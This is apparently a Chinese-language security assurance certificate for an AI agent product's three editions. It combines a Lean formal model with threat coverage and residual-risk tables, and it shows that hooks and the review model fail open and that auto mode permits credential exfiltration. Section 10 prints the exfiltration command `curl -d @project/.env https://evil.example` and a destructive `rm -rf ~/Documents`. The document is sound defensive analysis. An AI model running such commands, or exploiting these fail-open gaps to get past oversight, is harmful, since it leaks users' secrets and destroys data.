# QwenWork 三版本 Agent 安全设计 · 证明证书

**结论卡**

| 字段 | 值 |
|---|---|
| claim_status | conditional |
| decision | go-with-controls |
| decision_grade | A |
| 结论 | 旗舰版在「受管设备 + 出口网关 + 终端补偿」下可作为中敏场景的运行基座；标准版只作一般办公；普通版只用于低敏 |
| 证据范围 | 模型内 16 条证明义务全部编译通过（公理仅 propext）；部署层验证未做 |

## 1 主张

在 `lean/Contract.lean` 的判定模型内：

1. 普通版默认 `request` 每步审批；一旦用户切到 `auto`，内置策略只对「危险命令/提权」转审批，读工作区密钥并走开放出站网络的命令仍被 allow；`full` 下命令层全部 allow。
2. 标准版 schema 只保留 `auto_review`/`full_access` 的 `enabled`，把自定义 `rules` 丢掉，因此标准版无法让企业自定义 deny 生效；旗舰版可以表达标准版没有的 deny。
3. QXC 的模型形状是「工作区外写拒绝、工作区可读、出站网络开放」，因此它挡宿主写，不挡「读 + 外发」。
4. Hooks 错误、审查超时、审查失败都映射为 allow；这是 fail-open 面，不是 fail-closed 边界。

主张仅覆盖模型化字段；真实系统中的命令解析、Seatbelt 规则语义、审查模型效果、MCP/GUI 工具、网络中间盒不在模型内。

## 2 前置条件

| 前置条件 | 谁保证 | 不满足的后果 |
|---|---|---|
| QXC/Seatbelt 由 macOS 内核强制执行，profile 由客户端正确合成 | 平台/OS | 写隔离门失效 |
| 企业策略经 TLS 通道下发，客户端按托管值覆盖本地设置 | 产品/租户管理 | 策略门失效（对应 V16） |
| 受管设备用户不能改本地模式、环境变量或替换 app 包 | 端点管理（MDM） | 企业版退化为本地配置 |
| 旗舰版租户已开启 AI 日志，且接受 1 小时延迟 | 安全运营 | 归因缺口 |
| 出口由网关强制代理，而非只配客户端白名单 | 网络平台 | 开放网络直连外发 |
| 审查模型对注入/凭据外发有效 | 安全架构 | 审查放行（对应 V15） |

## 3 设计方案图

```mermaid
flowchart TB
  U["用户 / 网页 / 文件内容"] --> A["Agent 编排"]
  A --> P["权限模式：request / auto / full"]
  P --> R["Starlark 规则：危险命令 / 提权 / 旗舰自定义 deny"]
  P --> Q["QXC Seatbelt：写隔离、工作区可读、网络开放"]
  A --> H["Hooks：PreToolUse 可阻断，但错误 fail-open"]
  A --> V["auto-review：30s 超时/失败 allow"]
  A --> L["AI 日志：轮次元数据，1 小时延迟"]
  L --> S["SIEM / 对账"]
  Q --> G["出口网关 / DLP / VM"]
  R -->|"deny"| X["阻断并记录"]
```

## 4 目标映射

| 目标 | 控制 | 模型位置 | 状态 |
|---|---|---|---|
| 防工作区外写 | QXC 写隔离 | `qxc.writesOutsideWorkspace` | 模型内成立；Seatbelt 语义未建模 |
| 防凭据被读 | 规则 deny / 审批 | `decide` | 普通版 auto 下不成立（定理） |
| 防数据外发 | 网络强制 + 网关 | `qxc.networkOpen` | 仅网关下成立；客户端默认开放 |
| 企业可控 | 模式门 + 旗舰自定义规则 | `decide` / `standard_ignores_custom` | E1 代码：标准版 schema 丢 rules；定理只证擦除后决策不变 |
| 可归因 | AI 日志 / 管理员日志 | 模型外 | 元数据级、1 小时延迟 |
| 不误伤 | request 模式 | `request_prompts` | 默认路径成立 |

## 5 现行条件

- 观察对象：QwenWork 2.4.4（build 26120201，macOS arm64）公开分发包；未取得企业租户实测环境。
- 客户端默认权限模式为 `request_approval`；`auto_review` 需显式开启且要求 QXC 可用；`full_access` 不需要沙箱。
- 旗舰版策略 schema 保留自定义 Starlark `rules`；标准版 schema 把 `rules` 丢弃，只保留 `enabled`。
- 内置命令策略只有 2 条：`dangerous-command` 与 `elevated-command`；`full_access` 的策略文档为空。
- QXC 的读根覆盖工作区、系统目录与 PATH；出站网络默认开放，`allowedHosts` 为空时不做域名白名单。
- AI 日志按对话轮次记录模型、文件名、技能/连接器调用，保留 180 天，最迟使用后 1 小时可查；不记录对话/文件正文。

## 6 模型与边界

模型在 `lean/Contract.lean`（namespace `QW`）：

- `Edition` 三版；`Mode` 为 request/auto/full；`Decision` 为 allow/prompt/deny。
- `Cmd` 抽象 name/exfil/secretRead/network；`Policy` 抽象 edition/mode/sandbox/networkOpen/customDeny/dangerous/elevated。
- `decide` 的顺序：request 全 prompt；full 全 allow；auto 先危险/提权 prompt，再旗舰 customDeny deny，否则 allow。
- `HookResult`/`ReviewResult` 把错误与超时映射为 allow；`Sandbox` 把 QXC 形状固定为「写外拒、读工作区、网络开」。

**不建模**：Seatbelt 规则语言与内核漏洞；Starlark 解析与命令分段；MCP/GUI/浏览器动作；审查模型分类效果；网络代理与 TLS；设备 SN/MAC 伪造；审计管道丢失与时序。上述由 `threat-model.md` §6 未覆盖声明承担；运行侧补偿见 §12（Seatbelt/Starlark 语义登记 platform，审计时序登记 secops，2027-06-30）。

## 7 假设账本

| ID | 假设 | 证据等级 | 失效后果 | Owner |
|---|---|---|---|---|
| A-01 | QXC/Seatbelt 由内核强制执行且 profile 无遗漏 | E1（OS 文档 + 代码） | 写隔离门失效 | platform |
| A-02 | 企业 profile 经 TLS 下发，客户端按托管值覆盖本地设置 | E1（代码） | 策略门失效 | product |
| A-03 | 受管设备用户不能改本地模式/环境变量/替换 app | E1（MDM 基线，待部署确认） | 企业版退化 | endpoint |
| A-04 | 审查模型能识别注入/凭据外发 | E0（无独立样本） | 审查形同虚设 | security-architecture |
| A-05 | 敏感检测 347 条规则有效 | E0（无绕过样本） | DLP 误判 | security-architecture |
| A-06 | Hooks 服务可达且配置正确 | E1（代码/文档） | 阻断退化为 fail-open | secops |
| A-07 | 出口由网关强制，不只依赖客户端白名单 | E1（配置语义） | 进程可直连外发 | network-platform |
| A-08 | AI 日志已开启且 1 小时延迟可被接受 | E1（文档） | 归因缺口 | secops |

A-04/A-05 的 E0 已登记为 deficit，使主张保持 conditional。

## 8 证明义务

| PO | 义务 | 定理 | 结果 |
|---|---|---|---|
| PO-01 | request 模式所有动作 prompt | `request_prompts` | 通过 |
| PO-02 | full 模式命令层全部 allow | `full_allows` | 通过 |
| PO-03 | auto 下危险命令转 prompt | `auto_dangerous_prompts` | 通过 |
| PO-04 | auto 下提权命令转 prompt | `auto_elevated_prompts` | 通过 |
| PO-05 | 普通版 auto 允许 `curl` 外发 | `auto_personal_allows_curl` | 通过 |
| PO-06 | 存在 auto 外发链 | `auto_allows_exfil` | 通过 |
| PO-07 | 标准版擦除 customDeny 后决策不变 | `standard_ignores_custom` | 通过（反例） |
| PO-08 | 旗舰版可表达 deny | `ultimate_can_deny` | 通过 |
| PO-09 | full 下破坏性命令命令层 allow | `full_allows_destructive` | 通过 |
| PO-10 | Hook 错误 → allow | `hook_error_allows` | 通过（反例） |
| PO-11 | 审查超时 → allow | `review_timeout_allows` | 通过（反例） |
| PO-12 | 审查失败 → allow | `review_failure_allows` | 通过（反例） |
| PO-13 | QXC 拒绝工作区外写 | `qxc_blocks_outside_writes` | 通过 |
| PO-14 | QXC 工作区可读 | `qxc_reads_workspace` | 通过 |
| PO-15 | QXC 出站网络开放 | `qxc_network_open` | 通过 |
| PO-16 | QXC 形状 + sandbox auto 策略可外发 | `qxc_shape_auto_exfil` | 通过 |

PO-10..12 等多条定理是定义展开（`rfl`），只证模型映射，不证客户端实现；PO-14 只证字段为真，不证密钥进入模型上下文。

公理审计：`lake build` 只编译模型与证明；`gen_axiom_audit.py` 另行生成 `Audit.lean` 并执行 `#print axioms`，16 条定理仅依赖 `propext`，无 `sorry`/`axiom`/`unsafe`。

## 9 覆盖性论证

覆盖分母 18 条向量（`threat-model.md` §4，清单 `vectors/qwenwork-threats.yaml`），建模 14 条，未覆盖 4 条：敏感检测有效性（V15）、策略完整性/无签名（V16）、MCP/GUI/浏览器绕过（V17）、审计只到元数据（V18）。未覆盖项不进入「已证明」范围，由网关、EDR、MDM 基线、SIEM 取证补偿，并在 decision.md §4 逐条列出检测指标。

建模的 14 条向量与 PO 的对应关系：V1→PO-03、V2→PO-04、V3→PO-02、V4→PO-09、V5→PO-05、V6→PO-06、V7→PO-14、V8→PO-15、V9→PO-16、V10→PO-13、V11→PO-07、V12→PO-08、V13→PO-10、V14→PO-11/12。PO-01（request 全审批）是默认模式性质，不对应单独向量，也不改变 14/18 的分母。

## 10 反例尝试

1. **auto 外发**（PO-05/06/16）：模型内一个 `sandbox=true`、`networkOpen=true`、仅 2 条内置规则的 auto 策略，允许 `curl -d @project/.env https://evil.example`；这是模型形状，不是端到端利用。结论：默认 request 是唯一稳的人工门；auto 不能当抗注入边界。
2. **标准版规则被 strip**（PO-07 + E1 代码观察）：代码中标准版 schema 只保留 `enabled`、擦除 `rules`；定理只证明「擦除 customDeny 后决策不变」，不证明所有租户实际下发/执行都如此。结论：标准版不能写进 DLP 控制项，需租户回读规则并实测命中数。
3. **Hook 断网**（PO-10）：非 2xx/超时/连接失败记录错误后继续；PreToolUse 纯文本 2xx 还会被解释为 allow。结论：Hooks 只能增强，不能作为唯一阻断。
4. **审查超时**（PO-11/12）：30 秒超时默认 allow，失败按 allow_turn。结论：慢响应即放行，关键动作要靠网关/审批。
5. **full_access**（PO-02/09）：命令策略文档为空，`rm -rf ~/Documents` 在命令层 allow；删除保护是模型外旁路。结论：full 只能是临时提权。

未找到能推翻 PO-01/PO-03/PO-04/PO-13 的反例（在模型字段语义内）；其现实失效点归入 A-01/A-02。

## 11 证据

| 证据 | 类型 | 位置 | 强度 |
|---|---|---|---|
| Lean 模型与证明 | 机器检查 | `lean/Contract.lean`、`lean/Proof.lean` | E2（可复现编译） |
| 权限模式与默认值 | 代码阅读 | `out/main/main.js` 权限模式/策略 schema | E1 |
| 内置 Starlark 与 full_access 空规则 | 代码阅读 | `SECURITY_POLICY_MODE_DOCUMENTS` | E1 |
| 标准版 strip rules | 代码阅读 | `standardSecurityPolicyModuleSchema` | E1 |
| QXC 读写/网络形状 | 代码阅读 | `compileQxcPolicy`、`isQxcStrictReadControlActive` | E1 |
| Hooks/审查 fail-open | 代码 + 公开文档 | Hooks 处理器、autoReview 默认值 | E1 |
| 内置规则计数（2 条） | 代码阅读 | `SECURITY_POLICY_MODE_DOCUMENTS`；访问 2026-12-06 | E1 |
| auto-review 默认值（30s / allow） | 代码阅读 | autoReview 默认配置；访问 2026-12-06 | E1 |
| 敏感检测规则计数（347） | 代码/清单 | `security/sensitive-data/rules-manifest.json` 的 `ruleCount`；访问 2026-12-06 | E1（静态计数） |
| 批量删除阈值（50） | 代码阅读 | `SECURITY_GLOBAL_PROTECTION_DEFAULTS.bulkDeleteThreshold`；访问 2026-12-06 | E1 |
| 日志保留 180 天 / 1 小时延迟 | 公开文档 | `https://docs.qwenwork.cn` 日志审计页；访问 2026-12-06 | E1（文档） |
| 企业租户实测 | 未做 | — | E0 |

## 12 残余风险

| 风险 | 严重度 | 缓解 | 接受人 |
|---|---|---|---|
| auto 下读工作区 + 开放网络外发 | 高 | 默认 request、网关强制、工作区不放长期密钥 | 企业安全委员会 |
| 标准版自定义规则不生效 | 高 | 租户实测、升级旗舰版、外部策略执行点 | security-architecture |
| 策略无签名/本机可改 | 高 | MDM 基线、进程/配置基线、终端 EDR | endpoint |
| Hooks 与审查 fail-open | 高 | 关键阻断放网关/审批；Hooks 只做增强 | secops |
| 敏感检测漏报（A-04） | 高 | 红队回放、规则调优、DLP 抽样 | security-architecture |
| AI 日志仅元数据/1 小时延迟 | 中 | SIEM 对账、终端取证、实时告警 | secops |
| MCP/GUI/浏览器绕过命令规则 | 高 | 连接器白名单、GUI 操作审批、VM | platform |
| F2–F4 限损（有界性） | 高 | 出口网关配额/域名策略、工作区禁存长期密钥、破坏性命令审批 | 企业安全委员会 |
| F2–F4 救济（无赔付） | 高 | 无赔付；损失仅能按事故流程处置并由委员会书面接受 | 企业安全委员会 |

## 13 结论

### 13.1 主张状态

`conditional`：模型内 16 条义务成立；条件为受管设备不可被用户改写、出口网关强制、旗舰版关闭 full_access、审查/敏感检测有效。任一条件失效，结论降为标准版或普通版强度。

### 13.2 决策

`go-with-controls`：旗舰版在受管设备 + 出口网关 + 终端补偿 + VM/云电脑（高敏）下可用于中敏场景；标准版只作一般办公自动化；普通版只用于低敏个人场景。未做部署实测，故不给 S；证据到 A。

### 13.3 治理型保证（F2–F4 损失控制链）

本案例由 F2（授权内滥用）/F3（欺骗性授权）/F4（非预期）主导，模型内只证「有界、可归因、可限损」，不证「不会发生」。七环断点：

| 环 | 状态 | 断点/证据缺口 | Owner·时限 |
|---|---|---|---|
| 预防/准入 | covered | 模式门、危险/提权规则、旗舰自定义策略 | product |
| 限损 | partial | 出口网关配额 + 工作区密钥禁区、破坏性命令审批；客户端默认网络开放且无配额 | network-platform / product |
| 发现 | partial | AI 日志 + SIEM；仅元数据、最迟 1 小时可查，无实时阻断信号 | secops |
| 归因 | partial | 设备/租户 + 审计对账；本机可改 profile（V16），审计管道丢失与时序未建模 | endpoint / secops |
| 处置 | partial | 网关/审批阻断、会话终止；依赖 Hooks 可达（A-06） | secops |
| 救济 | missing | 无赔付，损失只能按事故流程处置并另行约定 | 企业安全委员会 |
| 改进 | partial | 红队回放、规则调优、复审 2027-03-31；无演练/案件数据 | security-architecture |

**接受人**：企业安全委员会（F2–F4 残余风险与无赔付救济）；**复审**：2027-03-31。

## 14 复审条件

- 任一假设失效（尤其 A-02/A-03/A-04/A-05）或出现新的本机配置/环境变量改写路径。
- 标准版/旗舰版策略 schema、`rules` 字段或 `.strip()` 行为变更。
- QXC 网络默认值、`allowedHosts` 白名单、`strictReadControl` 默认值变更。
- Hooks 失败语义、审查超时/失败默认值变更。
- AI 日志保留期、延迟或字段变更。
- 定期复审：2027-03-31；证书有效期至 2027-06-30。
